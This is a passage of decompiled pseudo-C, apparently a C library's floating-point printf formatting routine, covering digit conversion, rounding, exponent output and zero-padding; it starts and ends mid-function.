LAB_0010b48b:
            puVar13 = local_e0;
            bVar45 = false;
            local_138 = (uint *)CONCAT44(local_138._4_4_,uVar8);
            *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10b4ac;
            pad_part_0(puVar13,0x30,uVar8,uVar9);
            uVar8 = (uint)local_138;
          }
          puVar13 = local_148;
          if ((*local_e0 & 0x20) != 0) goto LAB_0010b527;
          local_138 = (uint *)CONCAT44(local_138._4_4_,uVar8);
          *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10b4d5;
          __fwritex(&uStack_68,puVar13);
          iVar15 = (uint)local_f8 - local_118._0_4_;
          uVar8 = (uint)local_138;
          if (0 < iVar15) goto LAB_0010b1ee;
LAB_0010b20f:
          puVar41 = local_128;
          puVar13 = local_130;
          if ((*local_e0 & 0x20) == 0) {
            local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar8);
            *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10b235;
            __fwritex(puVar13,puVar41);
            uVar8 = (uint)local_f8;
          }
        }
        else {
          if ((*local_e0 & 0x20) == 0) goto LAB_0010b449;
          bVar45 = (int)uVar8 <= (int)uVar9;
          if ((((local_ec ^ 0x10000) & 0x12000) == 0) && (!bVar45)) goto LAB_0010b48b;
LAB_0010b527:
          iVar15 = (uint)local_f8 - local_118._0_4_;
          if (0 < iVar15) {
LAB_0010b1ee:
            puVar13 = local_e0;
            local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar8);
            *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10b208;
            pad_part_0(puVar13,0x30,iVar15,0);
            uVar8 = (uint)local_f8;
            goto LAB_0010b20f;
          }
        }
        if ((((local_ec ^ 0x2000) & 0x12000) == 0) && (!bVar45)) goto LAB_0010a723;
        goto LAB_0010a748;
      }
      if ((int)(uint)local_f8 < 0) {
        local_f8 = (char *)CONCAT44(local_f8._4_4_,6);
        uVar16 = 1;
      }
      else {
        uVar16 = (uint)CONCAT71((int7)((ulong)*(undefined8 *)(puVar24 + lVar11 + -0x10) >> 8),
                                (uint)local_f8 != 0);
      }
    }
    else {
      if (local_118._0_4_ == 0x61) {
        local_bc = local_bc + -1;
        goto LAB_0010af8c;
      }
      if ((int)(uint)local_f8 < 0) {
        local_f8 = (char *)CONCAT44(local_f8._4_4_,6);
        uVar16 = 1;
      }
      else {
        uVar16 = (uint)CONCAT71((int7)((ulong)*(undefined8 *)(puVar24 + lVar11 + -0x10) >> 8),
                                (uint)local_f8 != 0);
      }
      lVar46 = lVar46 * (longdouble)_DAT_00115484;
      local_bc = local_bc + -0x1d;
    }
    iVar15 = local_bc;
    local_ca = in_FPUControlWord;
    local_128 = (uint *)(puVar24 + lVar11);
    if (-1 < local_bc) {
      local_128 = (uint *)(puVar24 + (long)iVar6 * 4 + lVar11 + -4);
    }
    local_cc = in_FPUControlWord | 0xc00;
    puVar13 = local_128;
    do {
      in_FPUControlWord = local_ca;
      puVar18 = puVar13 + 1;
      *puVar13 = (uint)(long)ROUND(lVar46);
      local_148 = (uint *)((long)ROUND(lVar46) & 0xffffffff);
      lVar46 = (lVar46 - (longdouble)(long)local_148) * (longdouble)_DAT_00115488;
      puVar13 = puVar18;
    } while (lVar46 != (longdouble)0);
    puVar13 = local_128;
    if (0 < iVar15) {
      local_148 = puVar41;
      do {
        iVar7 = 0x1d;
        if (iVar15 < 0x1e) {
          iVar7 = iVar15;
        }
        if (puVar13 <= puVar18 + -1) {
          uVar37 = 0;
          puVar41 = puVar18 + -1;
          do {
            puVar35 = puVar41 + -1;
            uVar30 = ((ulong)*puVar41 << ((byte)iVar7 & 0x3f)) + uVar37;
            uVar37 = uVar30 / 1000000000;
            uVar17 = (uint)uVar37;
            uVar37 = uVar37 & 0xffffffff;
            *puVar41 = (int)uVar30 + uVar17 * -1000000000;
            puVar41 = puVar35;
          } while (puVar13 <= puVar35);
          if (uVar17 != 0) {
            puVar13[-1] = uVar17;
            puVar13 = puVar13 + -1;
          }
        }
        for (; (puVar13 < puVar18 && (puVar18[-1] == 0)); puVar18 = puVar18 + -1) {
        }
        iVar15 = iVar15 - iVar7;
      } while (0 < iVar15);
      local_bc = iVar15;
      puVar41 = local_148;
    }
    if (iVar15 != 0) {
      local_158 = (longdouble)CONCAT28(local_158._8_2_,puVar41);
      local_168 = (undefined1 (*) [16])CONCAT44(local_168._4_4_,uVar8);
      local_170 = (uint *)CONCAT44(local_170._4_4_,uVar9);
      lVar28 = (ulong)((uint)local_f8 + 0x1d) / 9 + 1;
      local_148 = (uint *)(lVar28 * 4);
      do {
        if (iVar15 < -9) {
          iVar15 = iVar15 + 9;
          bVar29 = 9;
        }
        else {
          bVar29 = -(char)iVar15;
          iVar15 = 0;
        }
        if (puVar13 < puVar18) {
          puVar41 = puVar13;
          uVar9 = 0;
          do {
            puVar35 = puVar41 + 1;
            uVar8 = (*puVar41 & (1 << (bVar29 & 0x1f)) - 1U) * (1000000000 >> (bVar29 & 0x1f));
            *puVar41 = (*puVar41 >> (bVar29 & 0x1f)) + uVar9;
            puVar41 = puVar35;
            uVar9 = uVar8;
          } while (puVar35 < puVar18);
          puVar41 = puVar13 + 1;
          if (*puVar13 != 0) {
            puVar41 = puVar13;
          }
          if (uVar8 != 0) {
            *puVar18 = uVar8;
            puVar18 = puVar18 + 1;
          }
LAB_001098ba:
          puVar13 = puVar41;
          if (local_118._0_4_ == 0x66) {
LAB_0010a519:
            puVar41 = local_128;
          }
          if (lVar28 < (long)puVar18 - (long)puVar41 >> 2) {
            puVar18 = (uint *)((long)puVar41 + (long)local_148);
          }
        }
        else {
          if (*puVar13 == 0) {
            puVar41 = puVar13 + 1;
            goto LAB_001098ba;
          }
          if (local_118._0_4_ == 0x66) goto LAB_0010a519;
        }
      } while (iVar15 != 0);
      local_bc = 0;
      puVar41 = local_158._0_8_;
      uVar8 = (uint)local_168;
      uVar9 = (uint)local_170;
    }
    puVar35 = local_e0;
    uVar39 = (uint)puVar41;
    uVar17 = uVar39;
    iVar15 = (uint)local_f8;
    if (puVar13 < puVar18) {
      uVar17 = (int)((long)local_128 - (long)puVar13 >> 2) * 9;
      uVar36 = 10;
      if (9 < *puVar13) {
        do {
          uVar17 = uVar17 + 1;
          uVar36 = uVar36 * 10;
        } while (uVar36 <= *puVar13);
      }
      uVar36 = 0;
      if (local_118._0_4_ != 0x66) {
        uVar36 = uVar17;
      }
      iVar15 = (uint)local_f8 - uVar36;
    }
    iVar15 = iVar15 - (local_118._0_4_ == 0x67 & uVar16);
    if ((long)iVar15 < ((long)puVar18 - (long)local_128 >> 2) * 9 + -9) {
      iVar15 = iVar15 + 0x24000;
      uVar16 = 10;
      iVar7 = iVar15 % 9;
      puVar33 = local_128 + (long)(iVar15 / 9) + -0x3fff;
      iVar15 = iVar7 + 1;
      if (iVar7 != 8) {
        do {
          iVar15 = iVar15 + 1;
          uVar16 = uVar16 * 10;
        } while (iVar15 != 9);
      }
      uVar36 = *puVar33;
      uVar21 = uVar36 % uVar16;
      lVar46 = _DAT_00115400;
      if (uVar21 == 0) {
        puVar27 = puVar18;
        if (puVar18 != puVar33 + 1) {
          if ((((ulong)uVar36 / (ulong)uVar16 & 1) != 0) ||
             (((puVar13 < puVar33 && (uVar16 == 1000000000)) && ((puVar33[-1] & 1) != 0))))
          goto LAB_0010b3bd;
          lVar46 = (longdouble)_DAT_00115474;
          lVar47 = (longdouble)_DAT_00115478;
          goto LAB_00109a1f;
        }
      }
      else {
        if ((((ulong)uVar36 / (ulong)uVar16 & 1) == 0) &&
           (((uVar16 != 1000000000 || (puVar33 <= puVar13)) || ((puVar33[-1] & 1) == 0)))) {
          lVar46 = (longdouble)_DAT_00115474;
        }
        if (uVar21 < (uint)((int)uVar16 >> 1)) {
LAB_0010b3bd:
          lVar47 = (longdouble)_DAT_00115478;
        }
        else if ((uVar21 == (int)uVar16 >> 1) && (puVar18 == puVar33 + 1)) {
          lVar47 = (longdouble)1;
        }
        else {
          lVar47 = (longdouble)_DAT_0011547c;
        }
LAB_00109a1f:
        if (((uint)local_130 != 0) && ((char)*local_138 == '-')) {
          lVar46 = -lVar46;
          lVar47 = -lVar47;
        }
        if (lVar46 == lVar47 + lVar46) {
          *puVar33 = uVar36 - uVar21;
          puVar27 = puVar33 + 1;
        }
        else {
          uVar16 = (uVar36 - uVar21) + uVar16;
          *puVar33 = uVar16;
          if (uVar16 < 1000000000) {
            puVar27 = puVar33 + 1;
          }
          else {
            do {
              puVar27 = puVar33;
              puVar33 = puVar27 + -1;
              *puVar27 = 0;
              if (puVar33 < puVar13) {
                puVar13[-1] = 0;
                puVar13 = puVar13 + -1;
              }
              uVar16 = *puVar33;
              *puVar33 = uVar16 + 1;
            } while (999999999 < uVar16 + 1);
          }
          uVar17 = (int)((long)local_128 - (long)puVar13 >> 2) * 9;
          if (9 < *puVar13) {
            uVar16 = 10;
            do {
              uVar17 = uVar17 + 1;
              uVar16 = uVar16 * 10;
            } while (uVar16 <= *puVar13);
          }
        }
      }
      if (puVar27 < puVar18) {
        puVar18 = puVar27;
      }
    }
    for (; (puVar13 < puVar18 && (puVar18[-1] == 0)); puVar18 = puVar18 + -1) {
    }
    puVar25 = local_140;
    if (local_118._0_4_ == 0x67) {
      iVar15 = 1;
      if (0 < (int)(uint)local_f8) {
        iVar15 = (uint)local_f8;
      }
      if (((int)uVar17 < iVar15) && (-5 < (int)uVar17)) {
        uVar9 = uVar9 - 1;
        iVar15 = iVar15 - (uVar17 + 1);
        local_f8 = (char *)CONCAT44(local_f8._4_4_,iVar15);
        if ((local_ec & 8) == 0) {
          uVar36 = 9;
          if (((puVar13 < puVar18) && (uVar16 = puVar18[-1], uVar16 != 0)) &&
             (uVar36 = uVar39, uVar16 % 10 == 0)) {
LAB_0010ae30:
            uVar37 = (ulong)puVar41 & 0xffffffff;
            uVar21 = 10;
            do {
              uVar36 = (int)uVar37 + 1;
              uVar37 = (ulong)uVar36;
              uVar21 = uVar21 * 10;
            } while (uVar16 % uVar21 == 0);
          }
          if ((uVar9 | 0x20) != 0x66) goto LAB_0010ad2c;
          lVar28 = (((long)puVar18 - (long)local_128 >> 2) + -1) * 9 - (long)(int)uVar36;
          if (lVar28 < 0) {
            lVar28 = 0;
          }
          if ((int)(uint)local_f8 < lVar28) {
            lVar28 = (long)(int)(uint)local_f8;
          }
          if (lVar28 == 0) goto LAB_0010b2c2;
          if (0x7ffffffd < lVar28) goto LAB_00108f9e;
          iVar15 = (int)lVar28 + 2;
          local_f8 = (char *)CONCAT44(local_f8._4_4_,(int)lVar28);
          iVar7 = 0x7fffffff - iVar15;
        }
        else {
          if (iVar15 == 0) {
            local_118._0_4_ = uVar9 | 0x20;
            if ((uVar9 | 0x20) != 0x66) goto LAB_0010aebb;
            if (uVar17 == 0x7ffffffe) goto LAB_00108f9e;
            goto LAB_00109ad4;
          }
LAB_0010ad71:
          if (0x7ffffffd < (int)(uint)local_f8) goto LAB_00108f9e;
          iVar15 = (uint)local_f8 + 2;
          iVar7 = 0x7fffffff - iVar15;
          local_118._0_4_ = uVar9 | 0x20;
          if ((uVar9 | 0x20) != 0x66) goto LAB_0010aec6;
        }
        if (iVar7 < (int)uVar17) goto LAB_00108f9e;
        local_118._0_4_ = 0x66;
        if (0 < (int)uVar17) goto LAB_00109ade;
      }
      else {
        iVar7 = iVar15 + -1;
        uVar9 = uVar9 - 2;
        local_f8 = (char *)CONCAT44(local_f8._4_4_,iVar7);
        if ((local_ec & 8) == 0) {
          if ((puVar13 < puVar18) && (uVar16 = puVar18[-1], uVar16 != 0)) {
            uVar36 = uVar39;
            if (uVar16 % 10 == 0) goto LAB_0010ae30;
          }
          else {
            uVar36 = 9;
          }
LAB_0010ad2c:
          lVar28 = (((long)puVar18 - (long)local_128 >> 2) * 9 + -9 + (long)(int)uVar17) -
                   (long)(int)uVar36;
          if (lVar28 < 0) {
            lVar28 = 0;
          }
          if ((int)(uint)local_f8 < lVar28) {
            lVar28 = (long)(int)(uint)local_f8;
          }
          if (lVar28 == 0) {
            local_118._0_4_ = uVar9 | 0x20;
            goto LAB_0010b2a3;
          }
          local_f8 = (char *)CONCAT44(local_f8._4_4_,(int)lVar28);
          goto LAB_0010ad71;
        }
        if (iVar7 == 0) {
          iVar15 = 2;
          iVar7 = 0x7ffffffd;
          local_118._0_4_ = uVar9 | 0x20;
          uVar16 = -uVar17;
          if (0 < (int)uVar17) {
            uVar16 = uVar17;
          }
          uVar37 = (ulong)(int)uVar16;
          if (9 < (int)uVar16) goto LAB_0010aed9;
          goto LAB_0010b87f;
        }
        if (iVar7 == 0x7ffffffe) goto LAB_00108f9e;
        iVar15 = iVar15 + 1;
        local_118._0_4_ = uVar9 | 0x20;
        iVar7 = 0x7fffffff - iVar15;
LAB_0010aec6:
        uVar16 = -uVar17;
        if (0 < (int)uVar17) {
          uVar16 = uVar17;
        }
        uVar37 = (ulong)(int)uVar16;
        if (9 < (int)uVar16) {
LAB_0010aed9:
          pcVar44 = acStack_8a + 2;
          uVar30 = uVar37;
          do {
            pcVar44 = pcVar44 + -1;
            uVar37 = uVar30 / 10;
            *pcVar44 = (char)uVar30 + (char)uVar37 * -10 + '0';
            bVar45 = 99 < uVar30;
            uVar30 = uVar37;
          } while (bVar45);
LAB_0010af14:
          cVar20 = (char)uVar9;
          local_160 = pcVar44 + -1;
          pcVar44[-1] = (char)uVar37 + '0';
          pcVar44 = acStack_8a + (2 - (long)local_160);
          goto joined_r0x0010af2b;
        }
        if (uVar37 != 0) {
LAB_0010b87f:
          pcVar44 = acStack_8a + 2;
          goto LAB_0010af14;
        }
        local_160 = acStack_8a + 2;
        do {
          cVar20 = (char)uVar9;
          local_160 = local_160 + -1;
          *local_160 = '0';
          pcVar44 = acStack_8a + (2 - (long)local_160);
joined_r0x0010af2b:
        } while ((long)pcVar44 < 2);
        local_160[-2] = cVar20;
        local_160[-1] = ((byte)((int)uVar17 >> 0x1f) & 2) + 0x2b;
        local_160 = local_160 + -2;
        if ((long)iVar7 < (long)(acStack_8a + (2 - (long)local_160))) goto LAB_00108f9e;
        iVar15 = iVar15 + (int)(acStack_8a + (2 - (long)local_160));
      }
LAB_00109aeb:
      iVar7 = iVar15;
      if ((int)(0x7fffffff - (uint)local_130) < iVar15) goto LAB_00108f9e;
    }
    else {
      if ((uint)local_f8 != 0) goto LAB_0010ad71;
      if ((local_ec & 8) == 0) {
LAB_0010b2a3:
        local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar39);
        iVar15 = 1;
        iVar7 = 0x7ffffffe;
        if (local_118._0_4_ != 0x66) goto LAB_0010aec6;
LAB_0010b2c2:
        iVar7 = 1;
        iVar15 = 1;
        if (uVar17 == 0x7fffffff) goto LAB_00108f9e;
        local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar39);
        if ((int)uVar17 < 1) {
          local_118._0_4_ = 0x66;
          goto LAB_00109aff;
        }
LAB_00109ade:
        local_118._0_4_ = 0x66;
        iVar15 = iVar15 + uVar17;
        goto LAB_00109aeb;
      }
      if (local_118._0_4_ != 0x66) {
LAB_0010aebb:
        iVar7 = 0x7ffffffd;
        iVar15 = 2;
        goto LAB_0010aec6;
      }
      if (0x7ffffffd < (int)uVar17) goto LAB_00108f9e;
LAB_00109ad4:
      iVar15 = 2;
      iVar7 = 2;
      if (0 < (int)uVar17) goto LAB_00109ade;
    }
LAB_00109aff:
    iVar7 = (uint)local_130 + iVar7;
    local_148 = (uint *)CONCAT44(local_148._4_4_,iVar7);
    local_158 = (longdouble)CONCAT91(local_158._1_9_,(int)uVar8 <= iVar7);
    if ((local_ec & 0x12000) == 0) {
      if (iVar7 < (int)uVar8) {
        local_168 = (undefined1 (*) [16])CONCAT44(local_168._4_4_,uVar8);
        local_170 = puVar18;
        *(undefined8 *)(puVar24 + lVar11 + -8) = 0x109b57;
        pad_part_0(puVar35,0x20,uVar8,iVar7);
        bVar29 = (byte)*puVar35;
        puVar18 = local_170;
        uVar8 = (uint)local_168;
      }
      else {
        bVar29 = (byte)*local_e0;
      }
      if ((bVar29 & 0x20) == 0) {
LAB_0010ac34:
        puVar35 = local_e0;
        puVar41 = local_138;
        lVar28 = (long)(int)(uint)local_130;
        local_168 = (undefined1 (*) [16])CONCAT44(local_168._4_4_,uVar8);
        local_170 = puVar18;
        *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10ac5c;
        __fwritex(puVar41,lVar28,puVar35);
        puVar18 = local_170;
        uVar8 = (uint)local_168;
        goto LAB_0010ac6a;
      }
    }
    else {
      if ((*local_e0 & 0x20) == 0) goto LAB_0010ac34;
LAB_0010ac6a:
      puVar41 = local_e0;
      if ((((local_ec ^ 0x10000) & 0x12000) == 0) && (local_158._0_1_ == '\0')) {
        uVar37 = (ulong)local_148 & 0xffffffff;
        local_130 = (uint *)CONCAT44(local_130._4_4_,uVar8);
        local_138 = puVar18;
        *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10acb5;
        pad_part_0(puVar41,0x30,uVar8,uVar37);
        puVar18 = local_138;
        uVar8 = (uint)local_130;
      }
    }
    puVar41 = local_e0;
    if (local_118._0_4_ == 0x66) {
      puVar41 = (uint *)(local_61 + 2);
      if (local_128 <= puVar13) {
        puVar13 = local_128;
      }
      uVar39 = 0x30303030;
      uVar9 = 0x30303030;
      uVar16 = 0x30303030;
      uVar17 = 0x30303030;
      puVar35 = puVar13;
      do {
        puVar33 = local_e0;
        uVar30 = (ulong)*puVar13;
        uVar37 = uVar30;
        puVar27 = puVar41;
        if (uVar30 < 10) {
          if (uVar30 != 0) goto LAB_0010aa69;
        }
        else {
          do {
            puVar27 = (uint *)((long)puVar27 + -1);
            uVar30 = uVar37 / 10;
            *(char *)puVar27 = (char)uVar37 + (char)uVar30 * -10 + '0';
            bVar45 = 99 < uVar37;
            uVar37 = uVar30;
          } while (bVar45);
LAB_0010aa69:
          *(char *)((long)puVar27 + -1) = (char)uVar30 + '0';
          puVar27 = (uint *)((long)puVar27 + -1);
        }
        if (puVar35 == puVar13) {
          if (puVar27 != puVar41) goto LAB_0010abcc;
          local_61[1] = '0';
          lVar28 = 1;
          puVar27 = (uint *)((long)local_61 + 1);
        }
        else if (&uStack_68 < puVar27) {
          uVar37 = (long)puVar27 - (long)&uStack_68;
          if (uVar37 - 1 < 0xf) {
LAB_0010aacf:
            puVar32 = (uint *)((long)puVar27 + -1);
            *(char *)puVar32 = '0';
            if (&uStack_68 < puVar32) {
              if (((ulong)(~(ulong)&uStack_68 + (long)puVar27) & 1) != 0) {
                puVar32 = (uint *)((long)puVar27 + -2);
                *(char *)puVar32 = '0';
                if (puVar32 <= &uStack_68) goto LAB_0010ab04;
              }
              do {
                *(char *)((long)puVar32 + -1) = '0';
                puVar32 = (uint *)((long)puVar32 + -2);
                *(char *)puVar32 = '0';
              } while (&uStack_68 < puVar32);
            }
          }
          else {
            uVar30 = uVar37 & 0xfffffffffffffff0;
            puVar32 = puVar27;
            if ((uVar37 & 0x10) == 0) goto LAB_0010aab7;
            puVar27[-4] = uVar9;
            puVar27[-3] = uVar16;
            puVar27[-2] = uVar17;
            puVar27[-1] = uVar39;
            puVar32 = puVar27 + -4;
            while (puVar32 != (uint *)((long)puVar27 - uVar30)) {
LAB_0010aab7:
              puVar32[-4] = uVar9;
              puVar32[-3] = uVar16;
              puVar32[-2] = uVar17;
              puVar32[-1] = uVar39;
              puVar32[-8] = uVar9;
              puVar32[-7] = uVar16;
              puVar32[-6] = uVar17;
              puVar32[-5] = uVar39;
              puVar32 = puVar32 + -8;
            }
            if (uVar30 != uVar37) {
              puVar27 = (uint *)((long)puVar27 - uVar30);
              goto LAB_0010aacf;
            }
          }
LAB_0010ab04:
          lVar28 = 9;
          puVar27 = &uStack_68;
        }
        else {
LAB_0010abcc:
          lVar28 = (long)puVar41 - (long)puVar27;
        }
        if ((*local_e0 & 0x20) == 0) {
          local_118._0_4_ = uVar8;
          local_138 = puVar18;
          local_130 = puVar35;
          *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10abf4;
          __fwritex(puVar27,lVar28,puVar33);
          puVar35 = local_130;
          puVar18 = local_138;
          uVar8 = local_118._0_4_;
          uVar9 = _DAT_00115410;
          uVar16 = _UNK_00115414;
          uVar17 = _UNK_00115418;
          uVar39 = _UNK_0011541c;
        }
        puVar33 = local_e0;
        puVar13 = puVar13 + 1;
      } while (puVar13 <= local_128);
      if ((uint)local_f8 == 0) {
        if (((local_ec & 8) == 0) || ((*local_e0 & 0x20) != 0)) goto LAB_00109d8d;
        local_118._0_4_ = uVar8;
        *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10ab70;
        __fwritex(&DAT_0011517f,1);
        uVar8 = local_118._0_4_;
      }
      else {
        lVar28 = (long)local_128 - (long)puVar35;
        if ((char *)((long)local_128 + 1U) < (char *)((long)puVar35 + 1U)) {
          lVar28 = 0;
        }
        puVar35 = (uint *)((long)puVar35 + lVar28 + 4);
        if ((*local_e0 & 0x20) == 0) {
          local_118._0_4_ = uVar8;
          local_130 = puVar18;
          local_128 = puVar35;
          *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10b902;
          __fwritex(&DAT_0011517f,1,puVar33);
          puVar35 = local_128;
          puVar18 = local_130;
          uVar8 = local_118._0_4_;
        }
        if ((0 < (int)(uint)local_f8) && (puVar35 < puVar18)) {
          uVar39 = 0x30303030;
          uVar9 = 0x30303030;
          uVar16 = 0x30303030;
          uVar17 = 0x30303030;
          do {
            puVar13 = local_e0;
            uVar30 = (ulong)*puVar35;
            uVar37 = uVar30;
            puVar33 = puVar41;
            if (uVar30 < 10) {
              puVar27 = puVar41;
              if (uVar30 != 0) goto LAB_0010b629;
LAB_0010b63c:
              uVar37 = (long)puVar27 - (long)&uStack_68;
              puVar33 = &uStack_68;
              if (0xe < uVar37 - 1) {
                uVar30 = uVar37 & 0xfffffffffffffff0;
                puVar32 = puVar27;
                if ((uVar37 & 0x10) == 0) goto LAB_0010b66f;
                puVar27[-4] = uVar9;
                puVar27[-3] = uVar16;
                puVar27[-2] = uVar17;
                puVar27[-1] = uVar39;
                puVar32 = puVar27 + -4;
                while (puVar32 != (uint *)((long)puVar27 - uVar30)) {
LAB_0010b66f:
                  puVar32[-4] = uVar9;
                  puVar32[-3] = uVar16;
                  puVar32[-2] = uVar17;
                  puVar32[-1] = uVar39;
                  puVar32[-8] = uVar9;
                  puVar32[-7] = uVar16;
                  puVar32[-6] = uVar17;
                  puVar32[-5] = uVar39;
                  puVar32 = puVar32 + -8;
                }
                if (uVar30 == uVar37) goto LAB_0010b6c0;
                puVar27 = (uint *)((long)puVar27 - uVar30);
              }
              puVar32 = (uint *)((long)puVar27 + -1);
              *(char *)puVar32 = '0';
              if (&uStack_68 < puVar32) {
                if (((int)puVar27 - 1U & 1) != 0) {
                  puVar32 = (uint *)((long)puVar27 + -2);
                  *(char *)puVar32 = '0';
                  if (puVar32 <= &uStack_68) goto LAB_0010b6c0;
                }
                do {
                  *(char *)((long)puVar32 + -1) = '0';
                  puVar32 = (uint *)((long)puVar32 + -2);
                  *(char *)puVar32 = '0';
                } while (&uStack_68 < puVar32);
              }
            }
            else {
              do {
                puVar33 = (uint *)((long)puVar33 + -1);
                uVar30 = uVar37 / 10;
                *(char *)puVar33 = (char)uVar37 + (char)uVar30 * -10 + '0';
                bVar45 = 99 < uVar37;
                uVar37 = uVar30;
              } while (bVar45);
LAB_0010b629:
              puVar27 = (uint *)((long)puVar33 + -1);
              *(char *)((long)puVar33 + -1) = (char)uVar30 + '0';
              puVar33 = puVar27;
              if (&uStack_68 < puVar27) goto LAB_0010b63c;
            }
LAB_0010b6c0:
            if ((*local_e0 & 0x20) == 0) {
              local_118._0_8_ = puVar18;
              iVar15 = 9;
              if ((int)(uint)local_f8 < 10) {
                iVar15 = (uint)local_f8;
              }
              local_128 = puVar41;
              *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10b71d;
              __fwritex(puVar33,(long)iVar15,puVar13);
              puVar41 = local_128;
              puVar18 = (uint *)local_118._0_8_;
              uVar9 = _DAT_00115410;
              uVar16 = _UNK_00115414;
              uVar17 = _UNK_00115418;
              uVar39 = _UNK_0011541c;
            }
            puVar35 = puVar35 + 1;
            if ((puVar18 <= puVar35) || ((int)((uint)local_f8 + -9) < 1)) goto LAB_0010ab7e;
            local_f8 = (char *)CONCAT44(local_f8._4_4_,(uint)local_f8 + -9);
          } while( true );
        }
      }
      local_f8 = (char *)CONCAT44(local_f8._4_4_,(uint)local_f8 + 9);
LAB_0010ab7e:
      puVar13 = local_e0;
      uVar37 = (ulong)local_f8 & 0xffffffff;
      if (9 < (int)(uint)local_f8) {
        local_f8 = (char *)CONCAT44(local_f8._4_4_,uVar8);
        *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10abaa;
        pad_part_0(puVar13,0x30,uVar37,9);
        uVar8 = (uint)local_f8;
      }
    }
    else {
      if (puVar18 <= puVar13) {
        puVar18 = (uint *)((long)puVar13 + 4);
      }
      if ((-1 < (int)(uint)local_f8) && (puVar13 < puVar18)) {
        local_128 = (uint *)CONCAT44(local_128._4_4_,uVar8);
        uVar37 = (ulong)local_f8 & 0xffffffff;
        puVar4 = (undefined4 *)(local_61 + 2);
        local_118._0_4_ = local_ec & 8;
        auVar49._8_4_ = 0x30303030;
        auVar49._0_8_ = 0x3030303030303030;
        auVar49._12_4_ = 0x30303030;
        local_138 = puVar13;
        local_130 = puVar18;
        do {
          uVar9 = *puVar13;
          uVar30 = (ulong)uVar9;
          iVar15 = (int)uVar37;
          pauVar31 = (undefined1 (*) [16])puVar4;
          if (uVar9 < 10) {
            if (uVar30 == 0) goto LAB_0010a5d4;
            local_61[1] = (char)uVar9 + '0';
            pauVar31 = (undefined1 (*) [16])((long)local_61 + 1);
LAB_00109c3f:
            local_f8 = (char *)CONCAT44(local_f8._4_4_,iVar15);
            if (local_138 == puVar13) goto LAB_0010a5f4;
            if ((undefined1 (*) [16])&uStack_68 < pauVar31) {
LAB_00109c60:
              local_f8 = (char *)CONCAT44(local_f8._4_4_,iVar15);
              uVar37 = (long)pauVar31 - (long)&uStack_68;
              if (uVar37 - 1 < 0xf) {
LAB_00109cab:
                pauVar38 = (undefined1 (*) [16])((long)pauVar31[-1] + 0xf);
                (*pauVar38)[0] = 0x30;
                if ((undefined1 (*) [16])&uStack_68 < pauVar38) {
                  if (((long)*pauVar31 + ~(ulong)&uStack_68 & 1) != 0) {
                    pauVar38 = (undefined1 (*) [16])((long)pauVar31[-1] + 0xe);
                    (*pauVar38)[0] = 0x30;
                    if (pauVar38 <= (undefined1 (*) [16])&uStack_68) goto LAB_00109ce0;
                  }
                  do {
                    *(undefined1 *)((long)pauVar38[-1] + 0xf) = 0x30;
                    pauVar38 = (undefined1 (*) [16])((long)pauVar38[-1] + 0xe);
                    (*pauVar38)[0] = 0x30;
                  } while ((undefined1 (*) [16])&uStack_68 < pauVar38);
                }
              }
              else {
                uVar30 = uVar37 & 0xfffffffffffffff0;
                pauVar38 = pauVar31;
                if ((uVar37 & 0x10) == 0) goto LAB_00109c93;
                pauVar38 = pauVar31 + -1;
                pauVar31[-1] = auVar49;
                while (pauVar38 != (undefined1 (*) [16])((long)pauVar31 - uVar30)) {
LAB_00109c93:
                  pauVar38[-1] = auVar49;
                  pauVar38 = pauVar38 + -2;
                  *pauVar38 = auVar49;
                }
                if (uVar30 != uVar37) {
                  pauVar31 = (undefined1 (*) [16])((long)pauVar31 - uVar30);
                  goto LAB_00109cab;
                }
              }
LAB_00109ce0:
              uVar9 = *puVar41 & 0x20;
              pauVar31 = (undefined1 (*) [16])&uStack_68;
            }
            else {
              uVar9 = *puVar41 & 0x20;
            }
LAB_00109ce5:
            pauVar38 = (undefined1 (*) [16])((long)puVar4 - (long)pauVar31);
            if (uVar9 == 0) {
              pauVar12 = (undefined1 (*) [16])(long)iVar15;
              if ((long)pauVar38 < (long)iVar15) {
                pauVar12 = pauVar38;
              }
              local_168 = pauVar38;
              *(undefined8 *)(puVar24 + lVar11 + -8) = 0x109d0e;
              __fwritex(pauVar31,pauVar12,puVar41);
              auVar49._4_4_ = _UNK_00115414;
              auVar49._0_4_ = _DAT_00115410;
              auVar49._8_4_ = _UNK_00115418;
              auVar49._12_4_ = _UNK_0011541c;
              pauVar38 = local_168;
            }
          }
          else {
            do {
              pauVar38 = pauVar31;
              pauVar31 = (undefined1 (*) [16])((long)pauVar38[-1] + 0xf);
              cVar20 = (char)(uVar30 / 10);
              (*pauVar31)[0] = (char)uVar30 + cVar20 * -10 + '0';
              bVar45 = 99 < uVar30;
              uVar30 = uVar30 / 10;
            } while (bVar45);
            pauVar31 = (undefined1 (*) [16])((long)pauVar38[-1] + 0xe);
            *(char *)((long)pauVar38[-1] + 0xe) = cVar20 + '0';
            if (pauVar31 != (undefined1 (*) [16])puVar4) goto LAB_00109c3f;
LAB_0010a5d4:
            local_61[1] = '0';
            pauVar31 = (undefined1 (*) [16])((long)local_61 + 1);
            if (local_138 != puVar13) goto LAB_00109c60;
LAB_0010a5f4:
            local_f8 = (char *)CONCAT44(local_f8._4_4_,iVar15);
            pauVar38 = (undefined1 (*) [16])((long)*pauVar31 + 1);
            if ((*puVar41 & 0x20) == 0) {
              local_170 = (uint *)CONCAT44(local_170._4_4_,iVar15);
              local_168 = pauVar38;
              *(undefined8 *)(puVar24 + lVar11 + -8) = 0x10a89e;
              __fwritex(pauVar31,1,puVar41);
              uVar9 = *puVar41 & 0x20;
              auVar49._4_4_ = _UNK_00115414;
              auVar49._0_4_ = _DAT_00115410;
              auVar49._8_4_ = _UNK_00115418;
              auVar49._12_4_ = _UNK_0011541c;
              if (local_118._0_4_ == 0 && (uint)local_170 == 0) {
                local_f8 = (char *)((ulong)local_f8 & 0xffffffff00000000);
